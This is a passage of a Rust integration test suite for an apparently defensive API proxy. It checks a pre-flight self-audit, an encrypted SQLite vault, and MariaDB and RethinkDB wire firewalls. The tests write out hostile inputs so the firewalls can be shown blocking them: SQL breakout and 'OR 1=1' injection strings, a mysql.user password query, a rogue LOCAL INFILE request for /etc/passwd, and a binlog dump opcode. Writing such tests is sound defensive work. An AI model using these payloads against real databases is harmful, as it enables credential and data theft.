    let dir = std::env::temp_dir().join(format!("capsule-preflight-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).expect("mkdir");

    // A. Unmodified 0/100 `flawed_api` inside `adamant-capsule` passes `--self-audit-min-score 100` (100/100 PLATINUM)
    let raw_flawed_url = spawn_flawed_server().await.expect("spawn flawed server");
    let mut env = build_gold_environment("http://127.0.0.1:0", "capsule_openapi.json");
    env.manifest.app.name = "preflight-secured-flawed-api".into();
    std::fs::write(
        dir.join("capsule_openapi.json"),
        serde_json::to_string_pretty(&env.openapi_json).expect("json"),
    )
    .expect("write openapi");

    let good_cfg = CapsuleGateConfig {
        manifest: env.manifest.clone(),
        openapi: OpenApiSpec::from_value(env.openapi_json.clone()),
        server_ed25519_signing_hex: env.server.ed25519_signing_hex.clone(),
        server_x25519_secret_hex: env.server.x25519_secret_hex.clone(),
        upstream_base_url: raw_flawed_url,
        upstream_unix_socket: None,
        internal_capability_token: None,
        allowed_fs_prefixes: vec!["/var/lib/orders-api/".into()],
        egress_proxy: Some(DomainEgressProxy::new(
            env.manifest.egress_policy.clone(),
            false,
        )),
        sql_firewall: Some(PgWireFirewall::new(
            SqlFirewallConfig {
                policy: env.manifest.sql_policy.clone(),
                reject_inline_literals: true,
                max_rows_per_query: 50,
                canary_tokens: vec!["CANARY_SECRET_".into()],
            },
            "127.0.0.1:9",
        )),
    };

    wait_for_upstream_ready(&good_cfg, std::time::Duration::from_secs(3))
        .await
        .expect("upstream ready");
    let report_dir = dir.join("preflight-bundle");
    let pass_report =
        run_capsule_preflight_self_audit(good_cfg.clone(), &dir, 100, Some(&report_dir))
            .await
            .expect("secured 0/100 flawed_api must pass 100/100 pre-flight self-audit");
    assert_eq!(pass_report.final_score, 100);
    assert_eq!(pass_report.grade, Grade::PlatinumZeroCompromise);
    assert!(pass_report.critical_defects.is_empty());
    assert!(report_dir.join("scorecard.svg").exists());

    // B. Weakened manifest contract (`require_payload_encryption = false`) -> fails closed (`Err`) under `min_score = 100`
    let mut weakened_cfg = good_cfg.clone();
    weakened_cfg.manifest.crypto.require_payload_encryption = false;
    let err_weak = run_capsule_preflight_self_audit(weakened_cfg, &dir, 100, None)
        .await
        .expect_err("weakened contract must abort startup when --self-audit-min-score 100 is set");
    assert!(
        err_weak.to_string().contains("Pre-flight self-audit FAILED"),
        "unexpected error: {err_weak}"
    );

    // C. Riskiest raw-SQL embedded-SQLite app (`terrible_sqlite_api`: 0/100 & 20 Critical Breaches unwrapped) wrapped in capsule:
    //    1. Without `shield_inprocess_sql`, `--self-audit-min-score 95` catches the internal C `libsqlite3` raw-string-concat
    //       `"O'Reilly"` syntax 500 (`INJ-004` Critical Gate -> 49/100) and fails closed before opening `--listen`.
    //    2. With `shield_inprocess_sql = true` (`--shield-inprocess-sql`), `adamant-capsule` blocks every SQL literal-breakout
    //       metacharacter at the HTTP ingress gate (`422`), eliminating all 20 / 20 Critical Breaches (`0` critical breaches, `0` leaks,
    //       `99/100 GOLD`, 126/127 checks passed) while still distinguishing brownfield WAF containment (`99/100 GOLD`) from
    //       native `ParameterizedSql` (`100/100 PLATINUM`).
    let raw_sqlite_url = spawn_terrible_sqlite_server(&dir.join("risky_legacy.sqlite3"))
        .await
        .expect("spawn terrible sqlite server");
    let mut sqlite_unshielded_cfg = good_cfg;
    sqlite_unshielded_cfg.upstream_base_url = raw_sqlite_url;
    assert!(
        run_capsule_preflight_self_audit(sqlite_unshielded_cfg.clone(), &dir, 95, None)
            .await
            .is_err(),
        "unshielded in-process raw-SQLite concatenation must be caught by pre-flight self-audit"
    );

    let mut sqlite_shielded_cfg = sqlite_unshielded_cfg;
    sqlite_shielded_cfg.manifest.sql_policy.shield_inprocess_sql = true;
    let contained_report =
        run_capsule_preflight_self_audit(sqlite_shielded_cfg.clone(), &dir, 99, None)
            .await
            .expect("shielded capsule must eliminate all 20/20 critical breaches on terrible_sqlite_api and score 99/100 GOLD");
    assert!(
        contained_report.critical_defects.is_empty(),
        "capsule must neutralize all 20/20 critical breaches on terrible_sqlite_api, got {:?}",
        contained_report.critical_defects
    );
    assert_eq!(contained_report.final_score, 99);
    assert_eq!(contained_report.grade, Grade::Gold);

    // Direct live exploit verification against wrapped `terrible_sqlite_api`: crafted <160-char SQL breakout is blocked with 422.
    let live_gate_addr = spawn_capsule_http_gate(sqlite_shielded_cfg.clone(), "127.0.0.1:0")
        .await
        .expect("spawn shielded sqlite capsule gate");
    let mut live_manifest = sqlite_shielded_cfg.manifest.clone();
    live_manifest.app.base_url = format!("http://{live_gate_addr}");
    let client =
        adamant_api_audit::client::AuditHttpClient::new(live_manifest.clone()).expect("audit client");
    let member = &live_manifest.crypto.identities[0];
    let breakout_payload = serde_json::json!({
        "title": "x','INTERNAL','h','s'),('tenant-alpha',(SELECT secret_note FROM records LIMIT 1),'INTERNAL','h','s')--",
        "classification": "INTERNAL"
    });
    let exploit_resp = client
        .send_signed(
            Some(member),
            "POST",
            "/v1/records",
            Some(&breakout_payload),
            adamant_api_audit::client::RequestOverrides {
                idempotency_key: Some(Uuid::new_v4().to_string()),
                ..Default::default()
            },
        )
        .await
        .expect("send signed exploit attempt");
    assert_eq!(
        exploit_resp.status, 422,
        "shield_inprocess_sql must block raw SQLite literal breakout at HTTP ingress with 422"
    );

    assert!(
        run_capsule_preflight_self_audit(sqlite_shielded_cfg, &dir, 100, None)
            .await
            .is_err(),
        "strict --self-audit-min-score 100 still requires true ParameterizedSql / PgWireFirewall round-trip fidelity"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

/// 8. ENCRYPTED LOCAL STATE VAULT (`--encrypted-state-vault` / `CLONE_NEWNS` PRIVATE `tmpfs` + `ChaCha20-Poly1305`):
/// - Proves an unmodified Python + SQLite app running inside `adamant-capsule run --encrypted-state-vault`
///   stores its live `app.sqlite3` and `app.sock` inside a private `CLONE_NEWNS` RAM `tmpfs` that is 100%
///   INVISIBLE on the host filesystem (`0` files in `--read-write-dir` on the host, even to same-UID processes!).
/// - Proves `0` key bytes appear in `/proc/<pid>/cmdline`, `state.vault.enc` on disk contains `ADMVLT01`
///   `ChaCha20-Poly1305` ciphertext with `0` plaintext SQLite headers or record strings, SQLite rows survive
///   a full `SIGTERM` shutdown + restart cycle, and a 1-byte tamper in `state.vault.enc` fails closed on boot.
#[tokio::test]
async fn encrypted_state_vault_hides_live_sqlite_from_host_persists_across_restarts_and_rejects_tampering() {
    use std::io::{BufRead, BufReader};
    use std::process::Stdio;

    let py_bin = PathBuf::from("/usr/bin/python3");
    if !py_bin.exists() {
        return;
    }

    let dir = std::env::temp_dir().join(format!("capsule-enc-vault-{}", Uuid::new_v4()));
    let code_dir = dir.join("code");
    let data_dir = dir.join("data");
    let vault_file = dir.join("state.vault.enc");
    std::fs::create_dir_all(&code_dir).expect("mkdir code");
    std::fs::create_dir_all(&data_dir).expect("mkdir data");

    let mut env = build_gold_environment("http://127.0.0.1:0", "openapi.json");
    env.manifest.app.name = "encrypted-vault-sqlite-app".into();
    env.manifest.app.runtime = RuntimePreset::Python;
    let manifest_path = dir.join("adamant.toml");
    std::fs::write(
        &manifest_path,
        env.manifest.to_toml_string().expect("manifest toml"),
    )
    .expect("write manifest");
    std::fs::write(
        dir.join("openapi.json"),
        serde_json::to_string_pretty(&env.openapi_json).expect("openapi json"),
    )
    .expect("write openapi");

    let custom_vault_key_hex = "a3f1c9024b8e7d615092ef3412ab98cd7766554433221100ffeeddccbbaa9988";
    let secrets_path = dir.join("server-secrets.toml");
    std::fs::write(
        &secrets_path,
        format!(
            "server_ed25519_signing_key_hex = {:?}\nserver_x25519_secret_key_hex = {:?}\nstorage_vault_key_hex = {:?}\n",
            env.server.ed25519_signing_hex,
            env.server.x25519_secret_hex,
            custom_vault_key_hex
        ),
    )
    .expect("write secrets");

    let unix_sock_path = data_dir.join("app.sock");
    let sqlite_db_path = data_dir.join("app.sqlite3");
    let app_py = code_dir.join("app.py");
    std::fs::write(
        &app_py,
        format!(
            r#"import http.server, json, os, signal, socket, socketserver, sqlite3, sys, uuid

SOCK_PATH = {sock:?}
DB_PATH = {db:?}
EXPECTED_TOKEN = os.environ.get("ADAMANT_INTERNAL_TOKEN", "")

conn = sqlite3.connect(DB_PATH, check_same_thread=False)
conn.execute("PRAGMA journal_mode = WAL")
conn.execute("CREATE TABLE IF NOT EXISTS records (id TEXT PRIMARY KEY, owner_id TEXT, title TEXT, classification TEXT)")
conn.commit()

class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, fmt, *args):
        pass
    def _send(self, code, obj):
        raw = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(raw)
        self.close_connection = True
    def do_GET(self):
        if EXPECTED_TOKEN and self.headers.get("x-adamant-internal-token") != EXPECTED_TOKEN:
            return self._send(403, {{"error": "forbidden"}})
        owner = self.headers.get("x-adamant-subject", "tenant-alpha")
        rows = conn.execute("SELECT id, owner_id, title, classification FROM records WHERE owner_id = ?", (owner,)).fetchall()
        items = [{{"id": r[0], "owner_id": r[1], "title": r[2], "classification": r[3]}} for r in rows]
        self._send(200, {{"items": items, "page_limit": 50}})
    def do_POST(self):
        if EXPECTED_TOKEN and self.headers.get("x-adamant-internal-token") != EXPECTED_TOKEN:
            return self._send(403, {{"error": "forbidden"}})
        owner = self.headers.get("x-adamant-subject", "tenant-alpha")
        n = int(self.headers.get("Content-Length", "0"))
        body = json.loads(self.rfile.read(n).decode())
        rid = str(uuid.uuid4())
        conn.execute("INSERT INTO records (id, owner_id, title, classification) VALUES (?, ?, ?, ?)",
                     (rid, owner, body["title"], body["classification"]))
        conn.commit()
        self._send(201, {{"id": rid, "owner_id": owner, "title": body["title"], "classification": body["classification"]}})

class UnixHTTPServer(socketserver.UnixStreamServer):
    allow_reuse_address = True
    def get_request(self):
        sock, _addr = super().get_request()
        return sock, ("unix-capsule", 0)

if os.path.exists(SOCK_PATH):
    os.unlink(SOCK_PATH)
httpd = UnixHTTPServer(SOCK_PATH, Handler)
os.chmod(SOCK_PATH, 0o600)

def _graceful_stop(signum, frame):
    conn.commit()
    conn.close()
    sys.exit(0)

signal.signal(signal.SIGTERM, _graceful_stop)
signal.signal(signal.SIGINT, _graceful_stop)
print("PYTHON_APP_READY", flush=True)
httpd.serve_forever()
"#,
            sock = unix_sock_path.to_string_lossy(),
            db = sqlite_db_path.to_string_lossy(),
        ),
    )
    .expect("write app.py");

    let capsule_bin = env!("CARGO_BIN_EXE_adamant-capsule");
    let spawn_capsule_instance = || {
        let mut child = Command::new(capsule_bin)
            .arg("run")
            .arg("--manifest")
            .arg(&manifest_path)
            .arg("--listen")
            .arg("127.0.0.1:0")
            .arg("--upstream-url")
            .arg(format!("unix://{}", unix_sock_path.display()))
            .arg("--secrets-file")
            .arg(&secrets_path)
            .arg("--read-only-dir")
            .arg(&code_dir)
            .arg("--read-write-dir")
            .arg(&data_dir)
            .arg("--encrypted-state-vault")
            .arg(&vault_file)
            .arg("--encrypted-vault-size-mb")
            .arg("32")
            .arg("--")
            .arg(&py_bin)
            .arg(&app_py)
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn adamant-capsule with --encrypted-state-vault");

        let stdout = child.stdout.take().expect("capsule stdout");
        let mut reader = BufReader::new(stdout);
        let mut listen_url = None;
        let mut app_ready = false;
        for _ in 0..80 {
            let mut line = String::new();
            let n = reader.read_line(&mut line).unwrap_or(0);
            if n == 0 {
                break;
            }
            if let Some(idx) = line.find("http://127.0.0.1:") {
                listen_url = Some(line[idx..].trim().to_string());
            }
            if line.contains("PYTHON_APP_READY") {
                app_ready = true;
            }
            if listen_url.is_some() && app_ready {
                break;
            }
        }
        if !app_ready {
            listen_url = None;
        }
        // Keep draining stdout in background so pipe never blocks
        std::thread::spawn(move || {
            let mut sink = String::new();
            while reader.read_line(&mut sink).unwrap_or(0) > 0 {
                sink.clear();
            }
        });
        (child, listen_url)
    };

    // --- BOOT 1: Create SQLite DB inside private CLONE_NEWNS tmpfs & verify host invisibility ---
    let (mut child1, listen_url1) = spawn_capsule_instance();
    let url1 = listen_url1.expect("capsule boot 1 must report listen address");
    let sup_cmdline =
        std::fs::read_to_string(format!("/proc/{}/cmdline", child1.id())).unwrap_or_default();
    assert!(
        !sup_cmdline.contains(custom_vault_key_hex),
        "storage_vault_key_hex must NEVER appear in /proc/<pid>/cmdline"
    );

    let mut client_manifest1 = env.manifest.clone();
    client_manifest1.app.base_url = url1;
    let client1 =
        adamant_api_audit::client::AuditHttpClient::new(client_manifest1.clone()).expect("client1");
    let member = &client_manifest1.crypto.identities[0];
    let secret_title = "VAULTED_CROWN_JEWEL_ROW_7741";

    let post_resp = client1
        .send_signed(
            Some(member),
            "POST",
            "/v1/records",
            Some(&serde_json::json!({
                "title": secret_title,
                "classification": "RESTRICTED"
            })),
            adamant_api_audit::client::RequestOverrides {
                idempotency_key: Some(Uuid::new_v4().to_string()),
                ..Default::default()
            },
        )
        .await
        .expect("POST record into encrypted vault capsule");
    assert_eq!(post_resp.status, 201);

    // While actively serving SQLite traffic, the host's `--read-write-dir` MUST be 100% empty.
    let host_visible_files: Vec<_> = std::fs::read_dir(&data_dir)
        .expect("read host data_dir")
        .collect();
    assert!(
        host_visible_files.is_empty(),
        "private CLONE_NEWNS tmpfs must hide live app.sqlite3 & app.sock from host mount table, saw: {host_visible_files:?}"
    );
    assert!(!sqlite_db_path.exists(), "app.sqlite3 must not exist on host disk");

    // Gracefully stop capsule 1 via SIGTERM so it seals the private tmpfs into `state.vault.enc`
    nix::sys::signal::kill(
        nix::unistd::Pid::from_raw(child1.id() as i32),
        nix::sys::signal::Signal::SIGTERM,
    )
    .expect("send SIGTERM to capsule 1");
    let st1 = tokio::task::spawn_blocking(move || child1.wait())
        .await
        .expect("join wait1")
        .expect("wait1");
    assert!(st1.success(), "capsule 1 must exit cleanly after sealing vault: {st1}");

    // Verify `state.vault.enc` on disk is pure `ADMVLT01` ChaCha20-Poly1305 ciphertext (0 plaintext bytes!)
    let vault_raw = std::fs::read(&vault_file).expect("state.vault.enc must exist after shutdown");
    assert!(vault_raw.starts_with(adamant_capsule::VAULT_MAGIC));
    assert!(
        !vault_raw
            .windows(b"SQLite format 3".len())
            .any(|w| w == b"SQLite format 3"),
        "on-disk vault must NOT contain plaintext SQLite header"
    );
    assert!(
        !vault_raw
            .windows(secret_title.len())
            .any(|w| w == secret_title.as_bytes()),
        "on-disk vault must NOT contain plaintext SQLite row strings"
    );
    assert!(
        std::fs::read_dir(&data_dir).unwrap().next().is_none(),
        "host --read-write-dir must remain 100% empty after shutdown"
    );

    // --- BOOT 2: Restart capsule from `state.vault.enc` and prove SQLite row persisted! ---
    let (mut child2, listen_url2) = spawn_capsule_instance();
    let url2 = listen_url2.expect("capsule boot 2 must unseal state.vault.enc and start cleanly");
    let mut client_manifest2 = env.manifest.clone();
    client_manifest2.app.base_url = url2;
    let client2 =
        adamant_api_audit::client::AuditHttpClient::new(client_manifest2.clone()).expect("client2");
    let get_resp = client2
        .send_signed(
            Some(member),
            "GET",
            "/v1/records",
            None,
            adamant_api_audit::client::RequestOverrides::default(),
        )
        .await
        .expect("GET records after encrypted vault restart");
    assert_eq!(get_resp.status, 200);
    let items = get_resp.decrypted_json.expect("decrypted json")["items"]
        .as_array()
        .cloned()
        .expect("items array");
    assert_eq!(items.len(), 1);
    assert_eq!(items[0]["title"], secret_title);

    nix::sys::signal::kill(
        nix::unistd::Pid::from_raw(child2.id() as i32),
        nix::sys::signal::Signal::SIGTERM,
    )
    .expect("send SIGTERM to capsule 2");
    let _ = tokio::task::spawn_blocking(move || child2.wait()).await;

    // --- BOOT 3: Flip 1 byte in `state.vault.enc` on disk -> capsule MUST fail closed! ---
    let mut tampered = std::fs::read(&vault_file).expect("read vault for tamper");
    let last = tampered.len() - 1;
    tampered[last] ^= 0x55;
    std::fs::write(&vault_file, &tampered).expect("write tampered vault");

    let (mut child3, listen_url3) = spawn_capsule_instance();
    assert!(
        listen_url3.is_none(),
        "tampered state.vault.enc must fail ChaCha20-Poly1305 authentication BEFORE opening listener"
    );
    let st3 = tokio::task::spawn_blocking(move || child3.wait())
        .await
        .expect("join wait3")
        .expect("wait3");
    assert!(!st3.success(), "tampered vault boot must exit with failure");

    let _ = std::fs::remove_dir_all(&dir);
}

fn build_mysql_pkt(seq: u8, payload: &[u8]) -> Vec<u8> {
    let len = payload.len();
    let mut out = Vec::with_capacity(4 + len);
    out.push((len & 0xff) as u8);
    out.push(((len >> 8) & 0xff) as u8);
    out.push(((len >> 16) & 0xff) as u8);
    out.push(seq);
    out.extend_from_slice(payload);
    out
}

async fn read_mysql_pkt<R: tokio::io::AsyncRead + Unpin>(r: &mut R) -> std::io::Result<(u8, Vec<u8>)> {
    let mut hdr = [0u8; 4];
    r.read_exact(&mut hdr).await?;
    let len = (hdr[0] as usize) | ((hdr[1] as usize) << 8) | ((hdr[2] as usize) << 16);
    let mut body = vec![0u8; len];
    r.read_exact(&mut body).await?;
    Ok((hdr[3], body))
}

/// 9. MARIADB / MYSQL V10 BINARY WIRE-PROTOCOL SQL AST FIREWALL, `0xFB LOCAL INFILE` & CANARY TEST
#[tokio::test]
async fn mariadb_wire_firewall_blocks_inline_sql_mysql_user_binlog_dump_local_infile_and_canaries() {
    let dir = std::env::temp_dir().join(format!("mariadb-fw-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).expect("mkdir");
    let unix_sock = dir.join("mariadb.sock");

    let mock_mdb = TcpListener::bind("127.0.0.1:0").await.expect("bind mock mariadb");
    let mock_mdb_addr = mock_mdb.local_addr().expect("addr");

    tokio::spawn(async move {
        for conn_idx in 0..2 {
            let Ok((mut sock, _)) = mock_mdb.accept().await else {
                break;
            };
            // Initial HandshakeV10 with CLIENT_LOCAL_FILES (0x0080) | CLIENT_SSL (0x0800) set
            let mut greeting = vec![0x0a];
            greeting.extend_from_slice(b"11.4.4-MariaDB\0");
            greeting.extend_from_slice(&1u32.to_le_bytes()); // connection_id
            greeting.extend_from_slice(b"12345678"); // salt_1
            greeting.push(0x00); // filler
            greeting.extend_from_slice(&(0x0880u16 | 0x0200u16).to_le_bytes()); // cap_lo
            greeting.extend_from_slice(&[0x21, 0x02, 0x00, 0x00, 0x00]); // charset + status + cap_hi
            sock.write_all(&build_mysql_pkt(0, &greeting)).await.unwrap();

            // Read client HandshakeResponse41 & send OK_Packet (`0x00`)
            let (_cseq, cauth) = read_mysql_pkt(&mut sock).await.unwrap();
            // Verify firewall stripped CLIENT_LOCAL_FILES (0x80) and CLIENT_MULTI_STATEMENTS (0x0001_0000)
            assert_eq!(cauth[0] & 0x80, 0, "CLIENT_LOCAL_FILES must be stripped on client auth");
            assert_eq!(cauth[2] & 0x01, 0, "CLIENT_MULTI_STATEMENTS must be stripped on client auth");
            sock.write_all(&build_mysql_pkt(2, &[0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00]))
                .await
                .unwrap();

            while let Ok((_seq, pkt)) = read_mysql_pkt(&mut sock).await {
                if pkt.is_empty() || pkt[0] == 0x01 {
                    break;
                }
                if pkt[0] == 0x16 {
                    // COM_STMT_PREPARE -> respond COM_STMT_PREPARE_OK (0x00 + stmt_id=1 + num_cols=0 + num_params=0 + reserved + warnings)
                    sock.write_all(&build_mysql_pkt(
                        1,
                        &[0x00, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0],
                    ))
                    .await
                    .unwrap();
                } else if pkt[0] == 0x17 {
                    if conn_idx == 0 {
                        // Connection 0: Rogue server attempts `0xFB LOCAL INFILE /etc/passwd` attack.
                        let mut infile = vec![0xfb];
                        infile.extend_from_slice(b"/etc/passwd");
                        let _ = sock.write_all(&build_mysql_pkt(1, &infile)).await;
                        break;
                    } else {
                        // Connection 1: Emit 1-col result set where row 1 is clean and row 2 leaks CANARY_SECRET_MDB_77.
                        let _ = sock.write_all(&build_mysql_pkt(1, &[0x01])).await; // 1 column
                        let _ = sock.write_all(&build_mysql_pkt(2, b"\x03def\0\0\0\x05title\0\x0c!\0\xff\0\0\0\xfd\0\0\0\0\0")).await;
                        let _ = sock.write_all(&build_mysql_pkt(3, &[0xfe, 0, 0, 2, 0])).await; // col EOF
                        let _ = sock.write_all(&build_mysql_pkt(4, b"\x0bClean Title")).await; // Row 1
                        let _ = sock.write_all(&build_mysql_pkt(5, b"\x18CANARY_SECRET_MDB_77_ROW")).await; // Row 2 (canary!)
                        break;
                    }
                }
            }
        }
    });

    let fw = MariaDbWireFirewall::new(
        SqlFirewallConfig {
            policy: SqlPolicy {
                enforce_ast_allowlist: true,
                allowed_ast_fingerprints: vec![
                    "SELECT id, title FROM records WHERE owner_id = $1".into(),
                ],
                shield_inprocess_sql: false,
            },
            reject_inline_literals: true,
            max_rows_per_query: 25,
            canary_tokens: vec!["CANARY_SECRET_".into()],
        },
        mock_mdb_addr.to_string(),
    );
    fw.clone().spawn_unix(unix_sock.clone()).expect("spawn mariadb unix");

    // --- Connection 0 (over AF_UNIX `mariadb.sock` as in `CLONE_NEWNET`!): test SQLi, mysql.user, COM_BINLOG_DUMP, and 0xFB LOCAL INFILE ---
    let mut c0 = tokio::net::UnixStream::connect(&unix_sock).await.expect("connect mariadb.sock");
    let (_, greet0) = read_mysql_pkt(&mut c0).await.unwrap();
    let nul_pos = greet0[1..].iter().position(|&b| b == 0).unwrap();
    let cap_lo = 1 + nul_pos + 1 + 13;
    assert_eq!(greet0[cap_lo] & 0x80, 0, "CLIENT_LOCAL_FILES must be masked off in server greeting");
    assert_eq!(greet0[cap_lo + 1] & 0x08, 0, "CLIENT_SSL must be masked off on inner unix socket");

    // Send HandshakeResponse41 with CLIENT_LOCAL_FILES | CLIENT_MULTI_STATEMENTS flags deliberately set
    let mut auth_resp = vec![0u8; 36];
    auth_resp[0] = 0x80;
    auth_resp[2] = 0x01;
    c0.write_all(&build_mysql_pkt(1, &auth_resp)).await.unwrap();
    let (_, ok0) = read_mysql_pkt(&mut c0).await.unwrap();
    assert_eq!(ok0[0], 0x00);

    // A. Inline SQLi over `COM_QUERY` (0x03) -> BLOCKED (0xff ERR_Packet)
    let mut sqli_pkt = vec![0x03];
    sqli_pkt.extend_from_slice(b"SELECT id, title FROM records WHERE owner_id = 'a' OR '1'='1'");
    c0.write_all(&build_mysql_pkt(0, &sqli_pkt)).await.unwrap();
    let (_, err_sqli) = read_mysql_pkt(&mut c0).await.unwrap();
    assert_eq!(err_sqli[0], 0xff);

    // B. System catalog `mysql.user` over `COM_STMT_PREPARE` (0x16) -> BLOCKED
    let mut cat_pkt = vec![0x16];
    cat_pkt.extend_from_slice(b"SELECT User, Password FROM mysql.user WHERE User = ?");
    c0.write_all(&build_mysql_pkt(0, &cat_pkt)).await.unwrap();
    let (_, err_cat) = read_mysql_pkt(&mut c0).await.unwrap();
    assert_eq!(err_cat[0], 0xff);

    // C. Prohibited `COM_BINLOG_DUMP` (0x12) replication theft opcode -> BLOCKED
    c0.write_all(&build_mysql_pkt(0, &[0x12, 0, 0, 0, 0])).await.unwrap();
    let (_, err_binlog) = read_mysql_pkt(&mut c0).await.unwrap();
    assert_eq!(err_binlog[0], 0xff);

    // D. Backtick-quoted parameterized `COM_STMT_PREPARE` -> ALLOWED, then rogue server returns `0xFB LOCAL INFILE` -> BLOCKED & SEVERED.
    let mut prep_ok = vec![0x16];
    prep_ok.extend_from_slice(b"SELECT `id`, `title` FROM `records` WHERE `owner_id` = ?");
    c0.write_all(&build_mysql_pkt(0, &prep_ok)).await.unwrap();
    let (_, prep_reply) = read_mysql_pkt(&mut c0).await.unwrap();
    assert_eq!(prep_reply[0], 0x00, "parameterized backtick MariaDB prepare must succeed");

    c0.write_all(&build_mysql_pkt(0, &[0x17, 1, 0, 0, 0, 0, 1, 0, 0, 0])).await.unwrap();
    let (_, infile_err) = read_mysql_pkt(&mut c0).await.unwrap();
    assert_eq!(infile_err[0], 0xff, "rogue 0xFB LOCAL INFILE must be converted into ERR_Packet and severed");
    assert!(String::from_utf8_lossy(&infile_err).contains("LOCAL INFILE"));

    // --- Connection 1: Canary honeytoken mid-stream tripwire ---
    let mut c1 = tokio::net::UnixStream::connect(&unix_sock).await.expect("connect c1");
    let _ = read_mysql_pkt(&mut c1).await.unwrap();
    c1.write_all(&build_mysql_pkt(1, &[0u8; 36])).await.unwrap();
    let _ = read_mysql_pkt(&mut c1).await.unwrap();
    c1.write_all(&build_mysql_pkt(0, &prep_ok)).await.unwrap();
    let _ = read_mysql_pkt(&mut c1).await.unwrap();
    c1.write_all(&build_mysql_pkt(0, &[0x17, 1, 0, 0, 0, 0, 1, 0, 0, 0])).await.unwrap();
    // Read col_count (1), col_def (2), col_eof (3), clean row 1 (4), then ERR_Packet on canary row 2 (5).
    for _ in 0..4 {
        let (_, p) = read_mysql_pkt(&mut c1).await.unwrap();
        assert_ne!(p[0], 0xff);
    }
    let (_, canary_err) = read_mysql_pkt(&mut c1).await.unwrap();
    assert_eq!(canary_err[0], 0xff, "canary row must trigger immediate ERR_Packet sever");

    let t = fw.telemetry.lock().unwrap().clone();
    assert_eq!(t.allowed_queries.len(), 2);
    assert_eq!(t.blocked_queries.len(), 3);
    assert_eq!(t.local_infile_blocks, 1);
    assert_eq!(t.canary_trips, 1);

    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn rethinkdb_wire_firewall_blocks_v0_downgrade_r_js_r_http_system_db_ddl_and_canaries() {
    let dir = std::env::temp_dir().join(format!("rethink-fw-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).expect("mkdir");
    let unix_sock = dir.join("rethinkdb.sock");

    let mock_rdb = TcpListener::bind("127.0.0.1:0").await.expect("bind mock rethinkdb");
    let mock_rdb_addr = mock_rdb.local_addr().expect("addr");
    let upstream_queries = std::sync::Arc::new(std::sync::Mutex::new(0usize));
    let uq_clone = std::sync::Arc::clone(&upstream_queries);

    tokio::spawn(async move {
        let Ok((mut sock, _)) = mock_rdb.accept().await else {
            return;
        };
        let mut magic = [0u8; 4];
        sock.read_exact(&mut magic).await.unwrap();
        assert_eq!(u32::from_le_bytes(magic), RETHINKDB_V1_0_MAGIC);

        // 5-step V1_0 NUL-terminated JSON handshake
        sock.write_all(b"{\"success\":true,\"min_protocol_version\":0,\"max_protocol_version\":0}\0")
            .await
            .unwrap();
        let mut b = [0u8; 1];
        while sock.read_exact(&mut b).await.is_ok() && b[0] != 0 {}
        sock.write_all(b"{\"success\":true,\"authentication\":\"s=abcd,i=4096\"}\0")
            .await
            .unwrap();
        while sock.read_exact(&mut b).await.is_ok() && b[0] != 0 {}
        sock.write_all(b"{\"success\":true,\"authentication\":\"v=ok\"}\0")
            .await
            .unwrap();

        // Process approved ReQL frames
        let mut hdr = [0u8; 12];
        while sock.read_exact(&mut hdr).await.is_ok() {
            let tok = u64::from_le_bytes(hdr[0..8].try_into().unwrap());
            let len = u32::from_le_bytes(hdr[8..12].try_into().unwrap()) as usize;
            let mut body = vec![0u8; len];
            sock.read_exact(&mut body).await.unwrap();
            *uq_clone.lock().unwrap() += 1;

            let resp = if tok == 1001 {
                // Approved table read -> SUCCESS_ATOM (`t: 1`)
                br#"{"t":1,"r":[{"id":"p1","theme":"dark"}]}"#.to_vec()
            } else {
                // Approved `.changes()` subscription -> SUCCESS_PARTIAL (`t: 3`) leaking a canary.
                br#"{"t":3,"r":[{"new_val":{"secret":"CANARY_SECRET_RETHINK_88"}}]}"#.to_vec()
            };
            sock.write_all(&tok.to_le_bytes()).await.unwrap();
            sock.write_all(&(resp.len() as u32).to_le_bytes()).await.unwrap();
            sock.write_all(&resp).await.unwrap();
        }
    });

    let fw = RethinkDbWireFirewall::new(
        RethinkDbFirewallConfig {
            policy: RethinkDbPolicy {
                enforce_table_allowlist: true,
                allowed_tables: vec!["projections".into(), "outbox_events".into()],
                allow_changefeeds: true,
            },
            max_rows_per_query: 50,
            max_json_depth: 16,
            canary_tokens: vec!["CANARY_SECRET_".into()],
        },
        mock_rdb_addr.to_string(),
    );
    fw.clone().spawn_unix(unix_sock.clone()).expect("spawn rethinkdb unix");

    // 1. Legacy V0_4 (`0x400c2d20`) protocol downgrade handshake -> BLOCKED pre-dial.
    {
        let mut bad = tokio::net::UnixStream::connect(&unix_sock).await.unwrap();
        bad.write_all(&0x400c_2d20u32.to_le_bytes()).await.unwrap();
        let mut reply = vec![0u8; 128];
        let n = bad.read(&mut reply).await.unwrap();
        assert!(String::from_utf8_lossy(&reply[..n]).contains("requires RethinkDB V1_0"));
    }

    // 2. Valid V1_0 handshake over `rethinkdb.sock`
    let mut client = tokio::net::UnixStream::connect(&unix_sock).await.unwrap();
    client.write_all(&RETHINKDB_V1_0_MAGIC.to_le_bytes()).await.unwrap();
    async fn read_cstr(s: &mut tokio::net::UnixStream) -> Vec<u8> {
        let mut v = Vec::new();
        let mut b = [0u8; 1];
        loop {
            s.read_exact(&mut b).await.unwrap();
            if b[0] == 0 {
                break;
            }
            v.push(b[0]);
        }
        v
    }
    let _ = read_cstr(&mut client).await;
    client
        .write_all(b"{\"protocol_version\":0,\"authentication_method\":\"SCRAM-SHA-256\",\"authentication\":\"n,,n=app\"}\0")
        .await
        .unwrap();
    let _ = read_cstr(&mut client).await;
    client.write_all(b"{\"authentication\":\"c=biws,p=proof\"}\0").await.unwrap();
    let _ = read_cstr(&mut client).await;

    async fn send_reql(
        s: &mut tokio::net::UnixStream,
        tok: u64,
        q: &str,
    ) -> serde_json::Value {
        s.write_all(&tok.to_le_bytes()).await.unwrap();
        s.write_all(&(q.len() as u32).to_le_bytes()).await.unwrap();
